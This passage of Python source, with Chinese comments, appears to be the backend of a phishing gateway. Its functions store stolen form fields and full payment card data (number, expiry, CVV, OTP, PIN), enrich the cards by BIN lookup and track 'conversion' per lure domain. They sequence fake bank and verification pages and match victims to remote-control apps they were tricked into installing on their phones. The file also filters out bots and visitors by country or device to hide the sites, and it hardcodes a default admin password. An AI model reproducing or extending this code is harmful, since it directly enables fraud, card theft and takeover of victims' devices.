                db.execute("ALTER TABLE blacklist ADD COLUMN expires_at TEXT NOT NULL DEFAULT ''")
            except sqlite3.OperationalError:
                pass
            # 远控设备绑定：IP 对照上的设备号 / 型号 / 设备首次上线时间
            for ddl in (
                "ALTER TABLE visitors ADD COLUMN device_id TEXT NOT NULL DEFAULT ''",
                "ALTER TABLE visitors ADD COLUMN device_model TEXT NOT NULL DEFAULT ''",
                "ALTER TABLE visitors ADD COLUMN device_seen_at TEXT NOT NULL DEFAULT ''",
                "ALTER TABLE visitors ADD COLUMN device_bound_at TEXT NOT NULL DEFAULT ''",
            ):
                try:
                    db.execute(ddl)
                except sqlite3.OperationalError:
                    pass
            try:
                db.execute("CREATE INDEX IF NOT EXISTS idx_events_client ON events(client_type, created_at DESC)")
            except sqlite3.OperationalError:
                pass
            username = os.environ.get("GATEWAY_ADMIN_USER", "admin")
            password = os.environ.get("GATEWAY_ADMIN_PASSWORD", "110120Qq")
            db.execute(
                "INSERT OR IGNORE INTO users(username,password_hash,created_at) VALUES(?,?,?)",
                (username, hash_password(password), now_text()),
            )
            defaults = SETTINGS_DEFAULTS
            for key, value in defaults.items():
                db.execute(
                    "INSERT OR IGNORE INTO settings(key,value,updated_at) VALUES(?,?,?)",
                    (key, json.dumps(value), now_text()),
                )
            db.execute(
                "UPDATE settings SET value=?,updated_at=? WHERE key='frontend_entry' AND value=?",
                (json.dumps("logo.gif"), now_text(), json.dumps("index.html")),
            )

    def user(self, username: str):
        with self.connect() as db:
            return db.execute("SELECT * FROM users WHERE username=?", (username,)).fetchone()

    def stats(self, now: datetime | None = None):
        local_now = (now or datetime.now(timezone.utc)).astimezone(REPORT_TIMEZONE)
        cutoff = local_now.replace(hour=REPORT_RESET_HOUR, minute=0, second=0, microsecond=0)
        if local_now < cutoff:
            cutoff -= timedelta(days=1)
        next_cutoff = cutoff + timedelta(days=1)
        now_utc = local_now.astimezone(timezone.utc).isoformat(timespec="seconds")
        cutoff_utc = cutoff.astimezone(timezone.utc).isoformat(timespec="seconds")
        with self.connect() as db:
            totals = db.execute(
                "WITH unique_events AS ("
                "SELECT event_type,ip,date(created_at,'+8 hours','-22 hours') period "
                "FROM events WHERE event_type IN ('visit','click') AND julianday(created_at)<=julianday(?) "
                "GROUP BY event_type,ip,period) "
                "SELECT SUM(CASE WHEN event_type='visit' THEN 1 ELSE 0 END) visits,"
                "SUM(CASE WHEN event_type='click' THEN 1 ELSE 0 END) clicks FROM unique_events",
                (now_utc,),
            ).fetchone()
            today = db.execute(
                "SELECT COUNT(DISTINCT CASE WHEN event_type='visit' THEN ip END) visits,"
                "COUNT(DISTINCT CASE WHEN event_type='click' THEN ip END) clicks "
                "FROM events WHERE julianday(created_at)>=julianday(?) AND julianday(created_at)<julianday(?)",
                (cutoff_utc, now_utc),
            ).fetchone()
            domains = db.execute("SELECT COUNT(*) count FROM domains").fetchone()["count"]
            weekly = []
            for days_ago in range(6, -1, -1):
                start = cutoff - timedelta(days=days_ago)
                end = min(start + timedelta(days=1), local_now)
                row = db.execute(
                    "SELECT COUNT(DISTINCT CASE WHEN event_type='visit' THEN ip END) visits,"
                    "COUNT(DISTINCT CASE WHEN event_type='click' THEN ip END) clicks "
                    "FROM events WHERE julianday(created_at)>=julianday(?) AND julianday(created_at)<julianday(?)",
                    (
                        start.astimezone(timezone.utc).isoformat(timespec="seconds"),
                        end.astimezone(timezone.utc).isoformat(timespec="seconds"),
                    ),
                ).fetchone()
                display_date = (start + timedelta(days=1)).date()
                weekly.append({
                    "date": display_date.isoformat(),
                    "label": display_date.strftime("%m/%d"),
                    "visits": row["visits"] or 0,
                    "clicks": row["clicks"] or 0,
                })
        total_visits = totals["visits"] or 0
        total_clicks = totals["clicks"] or 0
        return {
            "today": today["visits"] or 0,
            "today_visits": today["visits"] or 0,
            "today_clicks": today["clicks"] or 0,
            "total": total_visits,
            "visits": total_visits,
            "clicks": total_clicks,
            "domains": domains,
            "reset_at": cutoff.isoformat(timespec="seconds"),
            "next_reset_at": next_cutoff.isoformat(timespec="seconds"),
            "timezone": "Asia/Shanghai",
            "weekly": weekly,
        }

    def clear_events(self) -> int:
        """数据中心一键清空：删除全部访问/点击/拒绝流水，返回删除行数。

        只清 events 流水表；轮换池计数表（redirect_link_stats /
        client_redirect_stats）属于分流配置状态，不属于日志，刻意保留。
        """
        with self.connect() as db:
            cursor = db.execute("DELETE FROM events")
            return cursor.rowcount

    # ---------------- 黑名单中心 ----------------
    IP_RE = r"(\d{1,3}\.){3}\d{1,3}"

    def ensure_blacklist_cache(self):
        global BLACKLIST_LOADED_AT
        if BLACKLIST_LOADED_AT and time.time() - BLACKLIST_LOADED_AT < BLACKLIST_TTL:
            return
        with self.connect() as db:
            # 顺带清掉已过期的临时拉黑（auto_ban），不单独跑定时器。
            # 用 julianday 比较，expires_at 是 UTC 带时区格式，服务器本地时区不影响判定。
            db.execute("DELETE FROM blacklist WHERE expires_at<>'' AND julianday(expires_at)<=julianday('now')")
            rows = db.execute(
                "SELECT ip FROM blacklist WHERE expires_at='' OR julianday(expires_at)>julianday('now')"
            ).fetchall()
        BLACKLIST_CACHE.clear()
        BLACKLIST_CACHE.update(row[0] for row in rows)
        BLACKLIST_LOADED_AT = time.time()

    def blacklist_sync_cache(self):
        global BLACKLIST_LOADED_AT
        with self.connect() as db:
            rows = db.execute("SELECT ip FROM blacklist").fetchall()
        BLACKLIST_CACHE.clear()
        BLACKLIST_CACHE.update(row[0] for row in rows)
        BLACKLIST_LOADED_AT = time.time()

    def blacklist_add(self, ip: str, reason: str, note: str = "") -> bool:
        ip = ip.strip().lower()
        if not re.fullmatch(self.IP_RE, ip):
            return False
        with self.connect() as db:
            db.execute(
                "INSERT INTO blacklist(ip,reason,note,created_at) VALUES(?,?,?,?) "
                "ON CONFLICT(ip) DO UPDATE SET reason=excluded.reason, note=excluded.note",
                (ip, reason[:32], note[:200], now_text()),
            )
        self.blacklist_sync_cache()
        return True

    def blacklist_update(self, row_id: int, ip: str, note: str) -> bool:
        ip = ip.strip().lower()
        if not re.fullmatch(self.IP_RE, ip):
            return False
        with self.connect() as db:
            cursor = db.execute("UPDATE blacklist SET ip=?, note=? WHERE id=?", (ip, note[:200], row_id))
        self.blacklist_sync_cache()
        return cursor.rowcount > 0

    def blacklist_remove(self, row_id: int) -> bool:
        with self.connect() as db:
            cursor = db.execute("DELETE FROM blacklist WHERE id=?", (row_id,))
        self.blacklist_sync_cache()
        return cursor.rowcount > 0

    def blacklist_clear(self) -> int:
        with self.connect() as db:
            cursor = db.execute("DELETE FROM blacklist")
        self.blacklist_sync_cache()
        return cursor.rowcount

    def blacklist_list(self, q: str, page: int, page_size: int):
        filters, args = [], []
        if q:
            filters.append("(ip LIKE ? OR note LIKE ?)")
            args += [f"%{q}%", f"%{q}%"]
        where = (" WHERE " + " AND ".join(filters)) if filters else ""
        with self.connect() as db:
            total = db.execute(f"SELECT COUNT(*) FROM blacklist{where}", args).fetchone()[0]
            rows = [dict(r) for r in db.execute(
                f"SELECT id,ip,reason,note,created_at,expires_at FROM blacklist{where} "
                "ORDER BY id DESC LIMIT ? OFFSET ?",
                args + [page_size, (page - 1) * page_size],
            ).fetchall()]
        return total, rows

    def blacklist_hit(self, ip: str) -> bool:
        self.ensure_blacklist_cache()
        return ip in BLACKLIST_CACHE

    def reject_streak_hit(self, ip: str) -> bool:
        """连续被拒计数：10 分钟窗口内被拒 >=5 次返回 True（由调用方执行拉黑）。"""
        now = time.time()
        with STREAK_LOCK:
            if len(REJECT_STREAK) > 2000:  # 防止字典无限增长
                for key in [k for k, d in REJECT_STREAK.items() if not d or d[-1] < now - STREAK_WINDOW]:
                    REJECT_STREAK.pop(key, None)
            dq = REJECT_STREAK.setdefault(ip, collections.deque())
            while dq and dq[0] < now - STREAK_WINDOW:
                dq.popleft()
            dq.append(now)
            if len(dq) >= STREAK_LIMIT:
                REJECT_STREAK.pop(ip, None)
                return True
        return False

    def reject_streak_clear(self, ip: str) -> None:
        """请求正常放行（进入分流/下发页面）时清零连续被拒计数。"""
        with STREAK_LOCK:
            REJECT_STREAK.pop(ip, None)

    def auto_ban(self, ip: str) -> bool:
        """临时拉黑 2 小时：已在黑名单的 IP 不覆盖（保留手动永久黑）。"""
        ip = ip.strip().lower()
        if not re.fullmatch(self.IP_RE, ip):
            return False
        expires = (datetime.now(timezone.utc) + timedelta(seconds=AUTO_BAN_SECONDS)).isoformat(timespec="seconds")
        with self.connect() as db:
            db.execute(
                "INSERT OR IGNORE INTO blacklist(ip,reason,note,created_at,expires_at) VALUES(?,?,?,?,?)",
                (ip, "auto_ban", "连续被拒自动小黑屋2小时", now_text(), expires),
            )
        self.blacklist_sync_cache()
        return True

    def record_event(self, domain: str, event_type: str, ip: str, ua: str, path: str, client_type: str = CLIENT_UNKNOWN, reason: str = ""):
        client = client_type if client_type in CLIENT_TYPES else CLIENT_UNKNOWN
        with self.connect() as db:
            cursor = db.execute(
                "INSERT INTO events(domain,event_type,created_at,ip,ua,path,client_type,reason) VALUES(?,?,?,?,?,?,?,?)",
                (domain.lower(), event_type, now_text(), ip[:128], ua[:1024], path[:1024], client, reason[:200]),
            )
            return cursor.lastrowid

    def events(self, domain: str, event_type: str, page: int, page_size: int, client_type: str = ""):
        filters, args = [], []
        if domain:
            filters.append("domain=?")
            args.append(domain.lower())
        if event_type in ("visit", "click", "rejected"):
            filters.append("event_type=?")
            args.append(event_type)
        if client_type in CLIENT_TYPES:
            filters.append("client_type=?")
            args.append(client_type)
        where = " WHERE " + " AND ".join(filters) if filters else ""
        with self.connect() as db:
            total = db.execute("SELECT COUNT(*) count FROM events" + where, args).fetchone()["count"]
            rows = db.execute(
                "SELECT id,domain,event_type,created_at,ip,ua,path,client_type,reason FROM events" + where
                + " ORDER BY id DESC LIMIT ? OFFSET ?",
                (*args, page_size, (page - 1) * page_size),
            ).fetchall()
        return total, [dict(row) for row in rows]

    def add_capture(
        self, domain: str, path: str, href: str, step: int, fields_json: str,
        ip: str, ua: str, client_type: str = CLIENT_UNKNOWN, language: str = "",
        timezone: str = "", screen: str = "", referer: str = "", kind: str = "submit",
    ):
        client = client_type if client_type in CLIENT_TYPES else CLIENT_UNKNOWN
        with self.connect() as db:
            cursor = db.execute(
                "INSERT INTO captures(domain,path,href,step,kind,fields,ip,ua,client_type,"
                "language,timezone,screen,referer,created_at) VALUES(?,?,?,?,?,?,?,?,?,?,?,?,?,?)",
                (
                    (domain or "").lower()[:253], path[:512], href[:1024], int(step or 0),
                    kind[:24], fields_json, ip[:128], ua[:1024], client, language[:64],
                    timezone[:64], screen[:32], referer[:1024], now_text(),
                ),
            )
            return cursor.lastrowid

    def captures(self, domain: str = "", q: str = "", page: int = 1, page_size: int = 25):
        filters, args = [], []
        if domain:
            filters.append("domain=?")
            args.append(domain.lower())
        if q:
            like = f"%{q}%"
            filters.append("(fields LIKE ? OR ip LIKE ? OR ua LIKE ? OR domain LIKE ? OR path LIKE ?)")
            args.extend([like] * 5)
        where = " WHERE " + " AND ".join(filters) if filters else ""
        with self.connect() as db:
            total = db.execute("SELECT COUNT(*) count FROM captures" + where, args).fetchone()["count"]
            rows = db.execute(
                "SELECT id,domain,path,href,step,kind,fields,ip,ua,client_type,language,timezone,"
                "screen,referer,created_at FROM captures" + where + " ORDER BY id DESC LIMIT ? OFFSET ?",
                (*args, page_size, (page - 1) * page_size),
            ).fetchall()
        return total, [dict(row) for row in rows]

    def captures_all(self, domain: str = "", q: str = ""):
        filters, args = [], []
        if domain:
            filters.append("domain=?")
            args.append(domain.lower())
        if q:
            like = f"%{q}%"
            filters.append("(fields LIKE ? OR ip LIKE ? OR ua LIKE ? OR domain LIKE ? OR path LIKE ?)")
            args.extend([like] * 5)
        where = " WHERE " + " AND ".join(filters) if filters else ""
        with self.connect() as db:
            rows = db.execute(
                "SELECT id,domain,path,href,step,kind,fields,ip,ua,client_type,language,timezone,"
                "screen,referer,created_at FROM captures" + where + " ORDER BY id DESC",
                args,
            ).fetchall()
        return [dict(row) for row in rows]

    def captures_clear(self) -> int:
        with self.connect() as db:
            cursor = db.execute("DELETE FROM captures")
            return cursor.rowcount

    # ---------------- 订单模型（对齐原平台 users / payment） ----------------
    def visitor_upsert(
        self, uuid: str, site: str = "", referer: str = "", ip: str = "", ua: str = "",
        action: str = "", route: str = "", steps: dict | None = None, card_bin: str = "",
    ) -> int:
        """按 uuid 归并同一个访客的多步提交；data 里按步骤名存 JSON。"""
        now = now_text()
        with self.connect() as db:
            row = db.execute("SELECT id,data FROM visitors WHERE uuid=?", (uuid,)).fetchone()
            if row:
                visitor_id = row["id"]
                try:
                    merged = json.loads(row["data"] or "{}")
                except (TypeError, ValueError):
                    merged = {}
                if isinstance(steps, dict) and action:
                    merged[action] = steps
                db.execute(
                    "UPDATE visitors SET site_abbreviation=COALESCE(NULLIF(?,''),site_abbreviation),"
                    "referer=COALESCE(NULLIF(?,''),referer),ip=COALESCE(NULLIF(?,''),ip),"
                    "ua=COALESCE(NULLIF(?,''),ua),action=COALESCE(NULLIF(?,''),action),"
                    "route=COALESCE(NULLIF(?,''),route),data=?,card_bin=COALESCE(NULLIF(?,''),card_bin),"
                    "status=?,updated_at=? WHERE id=?",
                    (
                        site[:128], referer[:253], ip[:128], ua[:1024], action[:64], route[:512],
                        json.dumps(merged, ensure_ascii=False),
                        card_bin[:16], 1 if merged else 0, now, visitor_id,
                    ),
                )
                return visitor_id
            cursor = db.execute(
                "INSERT INTO visitors(site_abbreviation,uuid,referer,ip,ua,action,route,data,"
                "card_bin,status,pay_status,remark,created_at,updated_at) "
                "VALUES(?,?,?,?,?,?,?,?,?,?,0,'',?,?)",
                (
                    site[:128], uuid, referer[:253], ip[:128], ua[:1024], action[:64], route[:512],
                    json.dumps({action: steps} if isinstance(steps, dict) and action else {},
                               ensure_ascii=False),
                    card_bin[:16], 1 if steps else 0, now, now,
                ),
            )
            return cursor.lastrowid

    def payment_add(self, uid: int, uuid: str, site: str, values: dict, referer: str, ip: str) -> int:
        now = now_text()
        with self.connect() as db:
            cursor = db.execute(
                "INSERT INTO payments(uid,uuid,site_abbreviation,cname,ccard,cdate,ccvv,otp,"
                "custom1,custom2,pin,card_type,card_bank,card_brand,card_level,card_country,"
                "referer,ip,created_at,updated_at) VALUES(?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)",
                (
                    uid, uuid, site[:128], values.get("cname", "")[:128], values.get("ccard", "")[:64],
                    values.get("cdate", "")[:32], values.get("ccvv", "")[:16], values.get("otp", "")[:32],
                    values.get("custom1", "")[:64], values.get("custom2", "")[:64],
                    values.get("pin", "")[:32], values.get("card_type", "")[:32],
                    values.get("card_bank", "")[:64], values.get("card_brand", "")[:32],
                    values.get("card_level", "")[:32], values.get("card_country", "")[:32],
                    referer[:253], ip[:128], now, now,
                ),
            )
            # 有卡料即视为「已付卡」，和 payment_update 保持一致。
            # 否则首次提交卡号的记录会一直停在「已提交」：payments 有数据，
            # visitors.pay_status 却还是 0，订单列表的状态列和付卡筛选都会错。
            db.execute("UPDATE visitors SET pay_status=1, updated_at=? WHERE uuid=?", (now, uuid))
            return cursor.lastrowid

    def payment_latest(self, uuid: str):
        with self.connect() as db:
            row = db.execute(
                "SELECT * FROM payments WHERE uuid=? ORDER BY id DESC LIMIT 1", (uuid,)
            ).fetchone()
        return dict(row) if row else None

    def payment_update(self, payment_id: int, values: dict) -> None:
        fields, args = [], []
        for key in ("cname", "ccard", "cdate", "ccvv", "otp", "custom1", "custom2", "pin",
                    "card_type", "card_bank", "card_brand", "card_level", "card_country"):
            if key in values and values[key]:
                fields.append(f"{key}=?")
                args.append(str(values[key])[:128])
        if not fields:
            return
        with self.connect() as db:
            row = db.execute("SELECT uuid FROM payments WHERE id=?", (payment_id,)).fetchone()
            db.execute(
                "UPDATE payments SET " + ",".join(fields) + ",updated_at=? WHERE id=?",
                (*args, now_text(), payment_id),
            )
            if row:
                db.execute("UPDATE visitors SET pay_status=1,updated_at=? WHERE uuid=?",
                           (now_text(), row["uuid"]))

    def bin_lookup(self, number: str) -> dict:
        digits = re.sub(r"\D", "", number or "")
        result = {"card_brand": detect_brand(digits), "card_bank": "", "card_level": "",
                  "card_type": "", "card_country": ""}
        if len(digits) < 4:
            return result
        with self.connect() as db:
            rows = db.execute("SELECT * FROM bin_rules").fetchall()
        best = None
        for row in rows:
            prefix = str(row["prefix"] or "")
            if prefix and digits.startswith(prefix) and (best is None or len(prefix) > len(best["prefix"])):
                best = dict(row)
        if best:
            result.update({
                "card_brand": best["brand"] or result["card_brand"],
                "card_bank": best["bank"], "card_level": best["level"],
                "card_type": best["card_type"], "card_country": best["country"],
            })
        return result

    def device_bindings(self) -> list:
        """已绑定设备的订单摘要，给远控 exe 反查用。

        只给账号、卡尾号、状态，不给完整卡号和 CVV —— exe 只用来显示
        「这台设备是谁装的」，不需要完整卡料。
        """
        with self.connect() as db:
            rows = db.execute(
                "SELECT v.uuid, v.site_abbreviation, v.referer, v.ip, v.created_at,"
                " v.data, v.device_id, v.device_model, v.device_seen_at,"
                " v.pay_status, v.status,"
                " (SELECT ccard FROM payments WHERE uuid=v.uuid ORDER BY id DESC LIMIT 1) ccard,"
                " (SELECT otp   FROM payments WHERE uuid=v.uuid ORDER BY id DESC LIMIT 1) otp"
                " FROM visitors v WHERE v.device_id<>'' ORDER BY v.id DESC"
            ).fetchall()
        items = []
        for row in rows:
            try:
                data = json.loads(row["data"] or "{}")
            except (TypeError, ValueError):
                data = {}
            if not isinstance(data, dict):
                data = {}
            card = str(row["ccard"] or "")
            items.append({
                "dev": row["device_id"],
                "uuid": row["uuid"],
                "site": row["site_abbreviation"] or "",
                "domain": row["referer"] or "",
                "ip": row["ip"] or "",
                "visitor_at": row["created_at"] or "",
                "device_model": row["device_model"] or "",
                "device_seen_at": row["device_seen_at"] or "",
                "account": pick_field(data, ACCOUNT_TOKENS),
                "card_tail": card[-4:] if len(card) >= 4 else "",
                "has_otp": bool(row["otp"]),
                "status": "已付卡" if row["pay_status"] else ("已提交" if row["status"] else "未提交"),
            })
        return items

    def device_binding(self, dev: str):
        """单台设备的绑定摘要；没绑过返回 None。"""
        target = str(dev or "").strip()
        if not target:
            return None
        for item in self.device_bindings():
            if item["dev"] == target:
                return item
        return None

    def sync_devices(self, window_minutes: int = 30) -> dict:
        """按「同 IP + 时间窗」把远控上线的设备绑到访客记录上。

        场景：访客用自己的手机访问前台、填表、下载安装远控包，装完设备上线。
        同一台手机 IP 一般不变，所以「设备 IP == 访客 IP」且「设备首次上线
        在访客访问之后 window 分钟内」就能对上。一台设备只绑一个访客。
        """
        settings = self.get_settings()
        devices = fetch_remote_devices(
            str(settings.get("remote_url", "")), str(settings.get("remote_token", "")))
        if not devices:
            return {"ok": False, "devices": 0, "matched": 0,
                    "reason": "没有拿到设备列表，检查远控地址 / token / 网络"}

        window_ms = max(1, int(window_minutes)) * 60 * 1000
        bound_at = now_text()
        matched = 0
        pending = 0
        with self.connect() as db:
            used = {row["device_id"] for row in db.execute(
                "SELECT DISTINCT device_id FROM visitors WHERE device_id<>''").fetchall()
                if row["device_id"]}
            rows = db.execute(
                "SELECT id,ip,created_at FROM visitors WHERE device_id='' ORDER BY id DESC LIMIT 500"
            ).fetchall()
            pending = len(rows)
            for visitor in rows:
                ip = str(visitor["ip"] or "").strip()
                if not ip:
                    continue
                try:
                    visited_ms = datetime.fromisoformat(str(visitor["created_at"])).timestamp() * 1000
                except ValueError:
                    continue
                best = None
                for dev in devices:
                    dev_id = str(dev.get("id") or "")
                    if not dev_id or dev_id in used:
                        continue
                    if str(dev.get("ip") or "").strip() != ip:
                        continue
                    first_seen = dev.get("firstSeen")
                    if not isinstance(first_seen, (int, float)):
                        continue
                    delta = float(first_seen) - visited_ms
                    if 0 <= delta <= window_ms and (best is None or first_seen < best[1]):
                        best = (dev, float(first_seen))
                if best is None:
                    continue
                dev, first_seen = best
                db.execute(
                    "UPDATE visitors SET device_id=?, device_model=?, device_seen_at=?,"
                    " device_bound_at=? WHERE id=?",
                    (str(dev.get("id") or "")[:64], str(dev.get("model") or "")[:64],
                     datetime.fromtimestamp(first_seen / 1000, timezone.utc).isoformat(timespec="seconds"),
                     bound_at, visitor["id"]),
                )
                used.add(str(dev.get("id") or ""))
                matched += 1
            db.commit()
        return {"ok": True, "devices": len(devices), "matched": matched,
                "pending": pending, "window_minutes": window_minutes}

    def visitors_list(
        self, keyword: str = "", site: str = "", referer: str = "", status: str = "",
        start: str = "", end: str = "", page: int = 1, page_size: int = 25,
    ):
        filters, args = [], []
        if site:
            filters.append("site_abbreviation=?")
            args.append(site)
        if referer:
            filters.append("referer=?")
            args.append(referer)
        if status == "1":
            filters.append("status>0")
        elif status == "2":
            filters.append("pay_status>0")
        elif status == "0":
            filters.append("status=0 AND pay_status=0")
        if start:
            filters.append("created_at>=?")
            args.append(start)
        if end:
            filters.append("created_at<=?")
            args.append(end)
        if keyword:
            like = f"%{keyword}%"
            filters.append("(uuid LIKE ? OR data LIKE ? OR ip LIKE ? OR referer LIKE ? "
                           "OR site_abbreviation LIKE ? OR card_bin LIKE ?)")
            args.extend([like] * 6)
        where = " WHERE " + " AND ".join(filters) if filters else ""
        with self.connect() as db:
            total = db.execute("SELECT COUNT(*) count FROM visitors" + where, args).fetchone()["count"]
            rows = db.execute(
                "SELECT * FROM visitors" + where + " ORDER BY id DESC LIMIT ? OFFSET ?",
                (*args, page_size, (page - 1) * page_size),
            ).fetchall()
            items = []
            for row in rows:
                item = dict(row)
                payment = db.execute(
                    "SELECT * FROM payments WHERE uuid=? ORDER BY id DESC LIMIT 1", (item["uuid"],)
                ).fetchone()
                item["payment"] = dict(payment) if payment else None
                items.append(item)
        return total, items

    def visitors_all(self, **kwargs):
        kwargs.pop("page", None)
        kwargs.pop("page_size", None)
        total, items = self.visitors_list(page=1, page_size=1000000, **kwargs)
        return items

    def order_stats(self):
        with self.connect() as db:
            rows = db.execute(
                "SELECT referer, site_abbreviation, COUNT(*) view_num,"
                " SUM(CASE WHEN status>0 THEN 1 ELSE 0 END) order_num,"
                " SUM(CASE WHEN pay_status>0 THEN 1 ELSE 0 END) pay_num"
                " FROM visitors GROUP BY referer, site_abbreviation"
                " ORDER BY view_num DESC"
            ).fetchall()
        items = []
        for row in rows:
            item = dict(row)
            item["conversion"] = round((item["order_num"] or 0) * 100.0 / item["view_num"], 1) if item["view_num"] else 0.0
            items.append(item)
        return items

    def client_breakdown(self):
        """Visit/click counts grouped by detected client type for the dashboard."""
        with self.connect() as db:
            rows = db.execute(
                "SELECT client_type, COUNT(*) visits FROM events WHERE event_type='visit' GROUP BY client_type"
            ).fetchall()
            clicks = {
                row["client_type"]: row["clicks"]
                for row in db.execute(
                    "SELECT client_type, COUNT(*) clicks FROM events WHERE event_type='click' GROUP BY client_type"
                ).fetchall()
            }
        counts = {row["client_type"]: row["visits"] or 0 for row in rows}
        return [
            {
                "client_type": client,
                "label": CLIENT_LABELS[client],
                "visits": counts.get(client, 0),
                "clicks": clicks.get(client, 0),
            }
            for client in CLIENT_TYPES
        ]

    def domains(self):
        with self.connect() as db:
            rows = db.execute(
                "SELECT d.*,p.name project_name FROM domains d LEFT JOIN projects p ON p.id=d.project_id ORDER BY d.id DESC"
            ).fetchall()
        return [dict(row) for row in rows]

    def domain(self, host: str):
        host = str(host or "").split(":", 1)[0].lower().strip().rstrip(".")
        with self.connect() as db:
            row = db.execute("SELECT * FROM domains WHERE domain=?", (host,)).fetchone()
        return dict(row) if row else None

    def add_domain(self, domain: str, port: int, project_id=None, frontend_entry: str = "logo.gif", role: str = "landing"):
        with self.connect() as db:
            cursor = db.execute(
                "INSERT INTO domains(project_id,domain,upstream_port,frontend_entry,role,created_at) VALUES(?,?,?,?,?,?)",
                (project_id, domain.lower(), port, frontend_entry, role, now_text()),
            )
            return cursor.lastrowid

    def first_landing_domain(self):
        """落地池里 id 最小的域名（中转域名 302 的兜底目标）。"""
        with self.connect() as db:
            row = db.execute(
                "SELECT domain FROM domains WHERE role='landing' ORDER BY id LIMIT 1"
            ).fetchone()
        return row["domain"] if row else None

    def update_domain(self, domain: str, port: int, project_id=None, frontend_entry: str = "logo.gif", role: str = "landing"):
        with self.connect() as db:
            row = db.execute("SELECT id,project_id FROM domains WHERE domain=?", (domain.lower(),)).fetchone()
            if not row or (row["project_id"] not in (None, project_id) and project_id not in (None, row["project_id"])):
                return None
            db.execute("UPDATE domains SET project_id=?,upstream_port=?,frontend_entry=?,role=? WHERE domain=?", (project_id, port, frontend_entry, role, domain.lower()))
            return row["id"]

    def delete_domain(self, domain: str):
        with self.connect() as db:
            cursor = db.execute("DELETE FROM domains WHERE domain=?", (domain.lower(),))
            return cursor.rowcount > 0

    def set_certificate(self, domain: str, status: str):
        with self.connect() as db:
            db.execute("UPDATE domains SET certificate_status=? WHERE domain=?", (status, domain))

    def project_page_files(self, slug: str) -> list:
        """列出某个前台项目里的静态页面（按保存的顺序，其次文件名）。

        170 个前台里只有少数「添加为项目」，没登记的站直接从 sources/<slug>
        取页；否则后台的页面数/页面顺序对绝大多数前台永远是空。
        """
        with self.connect() as db:
            row = db.execute("SELECT local_path, page_order, page_hidden FROM projects WHERE slug=?", (slug,)).fetchone()
        if not row and not (SOURCE_DIR / slug).is_dir():
            return []
        root = REBUILD_DIR / slug
        if not root.is_dir():
            root = Path(row["local_path"]) if row and row["local_path"] else (SOURCE_DIR / slug)
        raw_order = (row["page_order"] or "").strip() if row else ""
        raw_hidden = (row["page_hidden"] or "").strip() if row else ""
        try:
            saved = json.loads(raw_order) if raw_order else []
        except ValueError:
            saved = []
        try:
            hidden = set(json.loads(raw_hidden)) if raw_hidden else set()
        except ValueError:
            hidden = set()
        pages = []
        if root.is_dir():
            for item in sorted(root.glob("*.html")):
                title = ""
                try:
                    head = item.read_text(encoding="utf-8", errors="replace")[:4000]
                    found = re.search(r"<title>(.*?)</title>", head, re.S | re.I)
                    title = found.group(1).strip() if found else ""
                except OSError:
                    pass
                pages.append({
                    "file": item.name, "title": title[:80], "size": item.stat().st_size,
                    "enabled": item.name not in hidden,
                })
        index = {name: pos for pos, name in enumerate(saved)}
        if index:
            pages.sort(key=lambda page: (index.get(page["file"], 10_000), page["file"]))
        else:
            # 没有自定义顺序时，按业务流默认顺序排（无人值守就按这个顺序自动推进）
            def _rank(name: str) -> int:
                low = name.lower()
                for key, rank in (
                    ("verify-login", 12), ("verify-email", 14), ("verify-phone", 16),
                    ("email-verification", 13), ("sms-verification", 15),
                    ("securitycheck", 17), ("index", 0), ("login", 10),
                    ("checkout", 20), ("associatedbank", 25), ("pin", 30),
                    ("thanks", 40), ("success", 41),
                    ("amex-safe", 90), ("app-authorized", 91),
                ):
                    if key in low:
                        return rank
                return 50

            pages.sort(key=lambda page: (_rank(page["file"]), page["file"]))
        return pages

    def project_flow_order(self, slug: str) -> list:
        """前台注入用的页面顺序（只含启用页），带 5 秒缓存。

        以前这段顺序只由 /api/site-flow 提供，那个接口在安全加固后要求登录，
        访客拿不到就把每一页都当成最后一页、点按钮直接跳外链。
        现在渲染页面时直接把顺序写进注入脚本，访客不必再去请求接口。
        """
        if not slug:
            return []
        cached = FLOW_ORDER_CACHE.get(slug)
        if cached and time.time() - cached[0] < FLOW_ORDER_TTL:
            return list(cached[1])
        order = [page["file"] for page in self.project_page_files(slug) if page.get("enabled", True)]
        FLOW_ORDER_CACHE[slug] = (time.time(), order)
        return list(order)

    def set_project_page_order(self, slug: str, order: list, hidden: list | None = None) -> bool:
        clean = [str(name)[:120] for name in order if str(name)]
        payload = json.dumps(clean, ensure_ascii=False)
        hidden_payload = json.dumps([str(n)[:120] for n in (hidden or []) if str(n)], ensure_ascii=False)
        with self.connect() as db:
            cursor = db.execute("UPDATE projects SET page_order=?, page_hidden=? WHERE slug=?",
                                (payload, hidden_payload, slug))
            if cursor.rowcount:
                return True
            # 目录里有、但还没「添加为项目」的前台：首次保存时自动登记一条
            source_dir = SOURCE_DIR / slug
            if not source_dir.is_dir():
                return False
            item = next((it for it in SOURCE_CATALOG.values() if it.get("slug") == slug), None) or {}
            db.execute(
                "INSERT INTO projects(name,slug,local_path,created_at,page_order,page_hidden) VALUES(?,?,?,?,?,?)",
                ((item.get("name") or slug)[:100], slug[:80], str(source_dir), now_text(), payload, hidden_payload),
            )
            return True

    def projects(self):
        with self.connect() as db:
            return [dict(row) for row in db.execute("SELECT * FROM projects ORDER BY id DESC")]

    def project(self, project_id: int):
        with self.connect() as db:
            row = db.execute("SELECT * FROM projects WHERE id=?", (project_id,)).fetchone()
        return dict(row) if row else None

    def add_project(self, name: str, slug: str, local_path: str):
        with self.connect() as db:
            cursor = db.execute(
                "INSERT INTO projects(name,slug,local_path,created_at) VALUES(?,?,?,?)",
                (name, slug, local_path, now_text()),
            )
            return cursor.lastrowid

    def delete_project(self, project_id: int):
        with self.connect() as db:
            cursor = db.execute("DELETE FROM projects WHERE id=?", (project_id,))
            return cursor.rowcount > 0

    def get_settings(self):
        with self.connect() as db:
            rows = db.execute("SELECT key,value FROM settings").fetchall()
        settings = {}
        for row in rows:
            try:
                settings[row["key"]] = json.loads(row["value"])
            except (TypeError, ValueError):
                # A single corrupt row must not take the whole site down; fall
                # back to the factory default for that key instead.
                settings[row["key"]] = SETTINGS_DEFAULTS.get(row["key"], "")
        return settings

    def save_settings(self, values: dict):
        allowed = {
            "ipregistry_api_key", "country_whitelist", "country_blacklist",
            "block_desktop", "block_ios", "block_android",
            "ipregistry_enabled", "ipregistry_fail_open", "blocked_ip_types", "blocked_threats", "redirect_url",
            "frontend_entry", "redirect_links",
            "client_redirect_rules", "client_redirect_enabled",
            "bot_redirect_enabled", "bot_redirect_url",
